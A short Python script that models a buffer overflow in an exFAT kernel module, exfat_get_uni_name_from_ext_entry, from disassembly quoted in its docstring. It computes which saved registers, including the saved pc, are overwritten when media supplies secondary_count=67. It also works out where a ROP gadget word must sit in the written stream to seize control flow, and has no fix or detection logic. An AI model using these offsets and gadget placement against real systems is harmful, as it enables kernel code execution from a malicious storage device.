#!/usr/bin/env python3
"""
Model of the exFAT num_ext overflow, derived from exfat_core.ko
(sha256 9905f0dd...d48), disassembled this session.

Ground truth from the module, exfat_get_uni_name_from_ext_entry @0x1bc4:
    0x1bfc  ldrb r5, [r0, #1]              ; secondary_count, FROM MEDIA, unvalidated
    0x1c4c  mla  r5, r3(#0x1e), r5, r4     ; end  = dest + 30*n
    0x1c50  sub  r5, r5, #0x1e             ; end  = dest + 30*(n-1)
    0x1c6c  mov  r3, r4                    ; each element restarts at dest
    0x1c78  ldrh r2, [r1, #2]!             ; UTF-16 char from media
    0x1c80  strh r2, [r3], #2              ; store, no bound of its own
    0x1c88  cmp  r3, r4 ; bne              ; runs to end
    0x1c90  strh r8, [r4]                  ; NUL at the element end

Corrected predicate: the store does NOT stop at the register slots, it runs
through them to +30*(n-1).  A slot at offset X is hit iff X < 30*(n-1).
"""
STRIDE      = 30      # 0x1e
DEST_SIZE   = 520     # documented caller buffer
GADGET_WORD = bytes.fromhex('e89ce79c')   # ldm ip,{r2,r3,r4,r7,r8,r9,sb,sl,sp,lr,pc}
GADGET_OFF  = 1420    # doc: ip = uniname + 1420, and the blob injection offset

SLOTS = {520:'saved r4',524:'saved r5',528:'saved r6',532:'saved r7',
         536:'saved r8',540:'saved r9',544:'saved sl',548:'saved fp',
         552:'saved sp',556:'saved pc'}

def span(n):  return STRIDE*(n-1)

def hits(n, off):  return off < span(n)

def report(n, verbose=True):
    s = span(n)
    if verbose:
        print(f"secondary_count={n}  iterations={n-1}  span=+{s}  "
              f"past dest={s-DEST_SIZE}")
        for off in sorted(SLOTS):
            print(f"   +{off:4d} {SLOTS[off]:<9s} {'HIT' if hits(n,off) else '---'}")
        print(f"   gadget word at +{GADGET_OFF}: "
              f"{'HIT' if hits(n,GADGET_OFF+3) else 'MISS'}")
    return s

if __name__ == '__main__':
    s = report(67)
    assert s == 1980
    assert hits(67,1423) and hits(67,556)
    print("\n[CHECK] n=67 -> span 1980, gadget slot +1420 and saved-pc +556 both HIT")
    print("[CHECK] doc 5.1 agreed: 66 iterations, 1980 bytes spanned")
    # where must the gadget word sit?  within the written stream
    print(f"[CHECK] gadget word must occupy offsets +{GADGET_OFF}..+{GADGET_OFF+3}"
          f" of the stream; stream ends at +1980")
